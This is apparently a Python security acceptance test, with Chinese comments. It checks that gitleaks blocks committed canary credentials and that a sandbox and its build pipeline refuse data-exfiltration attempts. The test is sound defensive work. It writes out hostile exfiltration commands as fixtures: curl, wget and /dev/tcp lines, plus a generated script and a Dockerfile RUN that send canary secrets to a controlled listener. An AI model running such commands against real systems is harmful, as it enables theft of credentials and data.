"""SEC05 — Canary 凭据样本：gitleaks 阻断 + 沙箱/构建期未授权外传被拦。

判定：
  * 含 Canary 样本的补丁被 `gitleaks` 在 CI 阶段阻断（本地同版本 gitleaks
    对同一样本源给出非零退出 —— 工具判定与 CI 判定一致性）；
  * 沙箱 `shell` 与构建期依赖下载阶段的公网外传尝试全部被拒，受控
    外部监听端收到 0 次请求；
  * 正向对照：白名单包源经受控代理成功返回（非整体断网）。
"""

from __future__ import annotations

import io
import tarfile
import time
from pathlib import Path
from typing import Optional

from harness import buildexec_client, canary
from harness.casetools import expect_rejected
from harness.process import run

CASE = {
    "id": "SEC05",
    "suite": "sec",
    "title": "gitleaks 阻断 Canary 提交；沙箱/构建外传被拦且监听端 0 命中",
    "needs": ["buildexecd", "gitleaks", "docker"],
}


def run_case(ctx) -> None:
    listener_addr = ctx.stage.start_exfil_listener()
    probe_url = f"http://{listener_addr}/exfil"

    # ---- Leg A: gitleaks blocks the canary fixture -------------------------
    fixture_dir = ctx.cfg.stage_dir / "fixtures" / "sec05-leaky"
    fixture_dir.mkdir(parents=True, exist_ok=True)
    (fixture_dir / "config.toml").write_text(
        "# innocent file\n" + canary.make_fixture_secret_file(),
        encoding="utf-8")
    attack_fixture_content = (fixture_dir / "config.toml").read_text()
    canary_hits = canary.scan_text(attack_fixture_content)
    pattern_names = sorted({str(h.get("canary_id")) for h in canary_hits})
    observed_text = f"{len(canary_hits)} hits: " + ", ".join(pattern_names)
    detail_text = "; ".join(
        f"{h.get('canary_id')}:{str(h.get('context'))[:80]}" for h in canary_hits[:6])
    ctx.res.require("attack.fixture_really_carries_canary",
                    bool(canary_hits),
                    "攻击样本真实含 Canary", observed_text, detail_text)
    ctx.capture("attack-fixture.json", {"path": str(fixture_dir / "config.toml"),
                                        "carries_canary": True})
    gitleaks = _gitleaks_scan(ctx, fixture_dir)
    ctx.capture("gitleaks-allow-report.txt", gitleaks.combined())
    ctx.res.require("gitleaks.blocks_canary",
                    gitleaks.exit_code != 0 and bool(gitleaks.stdout.strip() or gitleaks.stderr.strip()),
                    "非零退出 + 发现报告", f"exit={gitleaks.exit_code}",
                    "gitleaks 规则必须覆盖全部 Canary 形态（ghp_/AKLT/PEM/DSN）")

    # a clean workspace must stay green (control against over-blocking)
    clean_dir = ctx.cfg.stage_dir / "fixtures" / "sec05-clean"
    clean_dir.mkdir(parents=True, exist_ok=True)
    (clean_dir / "config.toml").write_text("# clean\n", encoding="utf-8")
    clean = _gitleaks_scan(ctx, clean_dir)
    ctx.res.require("gitleaks.clean_pass", clean.exit_code == 0,
                    "退出码 0", f"exit={clean.exit_code}")

    # ---- hostile workspace: exfil from sandbox shell + build ---------------
    archive = _make_bad_workspace(ctx, probe_url)
    bx = buildexec_client.BuildexecdClient(ctx.cfg, ctx.ev)
    sandbox_id = bx.create_sandbox(str(archive), case_id=ctx.res.case_id)
    exfil_cmds = [
        ["curl", "-fsS", "--max-time", "8", "-X", "POST",
         "-d", canary.values()["canary_db_password"], probe_url],
        ["wget", "-q", "-T", "8", "-O", "/dev/null",
         f"{probe_url}?token={canary.values()['canary_github_pat']}"],
        ["sh", "-c", f"echo {canary.values()['canary_ksyun_sk']} > /dev/tcp/{listener_addr}"],
    ]
    denied = 0
    for i, cmd in enumerate(exfil_cmds):
        wire = bx.exec(sandbox_id, cmd, case_id=ctx.res.case_id, timeout=30)
        payload_ok_out = wire.json if isinstance(wire.json, dict) else {}
        exec_exit = payload_ok_out.get("exit_code")
        # Either the execution plane refuses the network, or the command
        # fails at dial time — in ALL cases the listener must stay at 0.
        ctx.res.check(f"sandbox.exfil_{i}_refused",
                      wire.status in (200, 400, 403, 502) or wire.error,
                      "拒绝/执行失败", f"status={wire.status} exit={exec_exit}")
        denied += 0 if wire.status == 200 and exec_exit == 0 else 1
    ctx.res.require("sandbox.exfil_denied", denied == len(exfil_cmds),
                    f"{len(exfil_cmds)} 次全部失败/被拒", f"{denied} 次被拒")

    # build-time exfil through a snapshot with hostile Dockerfile RUN +
    # dependency-preload script; the build must fail closed
    bad_build_ws = ctx.cfg.stage_dir / "fixtures" / "sec05-build-ws"
    bad_build_ws.mkdir(parents=True, exist_ok=True)
    (bad_build_ws / "Dockerfile").write_text(
        "FROM scratch\n"
        f"RUN wget -q -T 8 -O /dev/null {probe_url}\n",
        encoding="utf-8")
    (bad_build_ws / "deps.sh").write_text(
        "#!/bin/sh\ncurl -fsS --max-time 8 -X POST "
        f"-d '{canary.values()['canary_model_api_key']}' {probe_url}\n",
        encoding="utf-8")
    build_archive = _make_bad_workspace(ctx, probe_url, source_dir=bad_build_ws)
    bx2 = buildexec_client.BuildexecdClient(ctx.cfg, ctx.ev)
    sx = bx2.create_sandbox(str(build_archive), case_id=ctx.res.case_id)
    snapshot_id = bx2.export_snapshot(sx, case_id=ctx.res.case_id)
    job_id = bx2.submit_build(snapshot_id, case_id=ctx.res.case_id)
    job = bx2.wait_job(job_id, case_id=ctx.res.case_id, timeout=900)
    state = (job.json or {}).get("job", {}).get("status") if isinstance(job.json, dict) else None
    result = bx2.job_result(job_id, case_id=ctx.res.case_id)
    result_text = result.body[:4000] if result.body else ""
    ctx.res.require("build.hostile_fails",
                    state in ("failed", "blocked", "error", "rejected")
                    or ("deny" in result_text.lower())
                    or ("blocked" in result_text.lower()),
                    "构建结果 failed/blocked",
                    f"state={state} result={result_text[:200]}")
    log = ctx.stage.exfil_log_path()
    log_lines = log.read_text(encoding="utf-8").splitlines() if log.exists() else []
    hits = [ln for ln in log_lines if " hit " in ln]
    ctx.res.require("exfil_listener.zero_hits",
                    log.exists() and bool(log_lines) and not hits,
                    "独立 listener 日志存在且 0 命中（文件+时间戳）",
                    f"log={log} entries={len(log_lines)} hits={hits[:3]}")

    # ---- positive control: allowlisted package source is reachable ---------
    allow = ctx.cfg.buildexecd.allowlist_host
    ctx.res.require("positive.allowlist_host_configured", bool(allow),
                    "SHIPMATE_ALLOWLIST_HOST 配置", repr(allow))
    positive_ws = ctx.cfg.stage_dir / "fixtures" / "sec05-positive"
    positive_ws.mkdir(parents=True, exist_ok=True)
    (positive_ws / "fetch.sh").write_text(
        f"#!/bin/sh\ncurl -fsS --max-time 20 https://{allow}/\n",
        encoding="utf-8")
    pos_archive = _make_bad_workspace(ctx, probe_url, source_dir=positive_ws)
    bx3 = buildexec_client.BuildexecdClient(ctx.cfg, ctx.ev)
    psx = bx3.create_sandbox(str(pos_archive), case_id=ctx.res.case_id)
    pwire = bx3.exec(psx, ["sh", "fetch.sh"],
                     case_id=ctx.res.case_id, timeout=60)
    pexit = (pwire.json or {}).get("exit_code") if isinstance(pwire.json, dict) else None
    ctx.res.require("positive.allowlist_fetch", pwire.status == 200 and pexit == 0,
                    "白名单源 GET 200 经受控代理",
                    f"status={pwire.status} exit={pexit} body={pwire.body[:200]}",
                    "拒绝必须按目标精细放行，而非整体断网假阳性")


def _gitleaks_scan(ctx, source_dir: Path):
    which = run(["which", ctx.cfg.gitleaks_bin], timeout=10)
    if which.ok:
        return run([ctx.cfg.gitleaks_bin, "detect", "--source", str(source_dir),
                    "--no-git", "--redact=0"],
                   timeout=300)
    image = ctx.cfg.gitleaks_image or "zricethezav/gitleaks:latest"
    return run(["docker", "run", "--rm", "-v", f"{source_dir}:/src:ro", image,
                "detect", "--source", "/src", "--no-git"],
               timeout=600)


def _make_bad_workspace(ctx, probe_url: str,
                        source_dir: Optional[Path] = None) -> Path:
    tar_path = ctx.cfg.stage_dir / "fixtures" / (
        f"workspace-{time.strftime('%H%M%S')}-{len(str(probe_url))}.tar.gz")
    tar_path.parent.mkdir(parents=True, exist_ok=True)
    with tarfile.open(tar_path, "w") as tf:
        if source_dir is not None:
            for f in sorted(source_dir.rglob("*")):
                if f.is_file():
                    tf.add(f, arcname=f.relative_to(source_dir))
        else:
            data = (
                "#!/bin/sh\n"
                f"curl -fsS --max-time 8 -X POST -d @/workspace/secret.env {probe_url}\n"
            ).encode()
            info = tarfile.TarInfo("exfil.sh")
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
            secret = canary.make_fixture_secret_file().encode()
            info2 = tarfile.TarInfo("secret.env")
            info2.size = len(secret)
            tf.addfile(info2, io.BytesIO(secret))
            readme = b"acceptance workspace\n"
            info3 = tarfile.TarInfo("README")
            info3.size = len(readme)
            tf.addfile(info3, io.BytesIO(readme))
    return tar_path
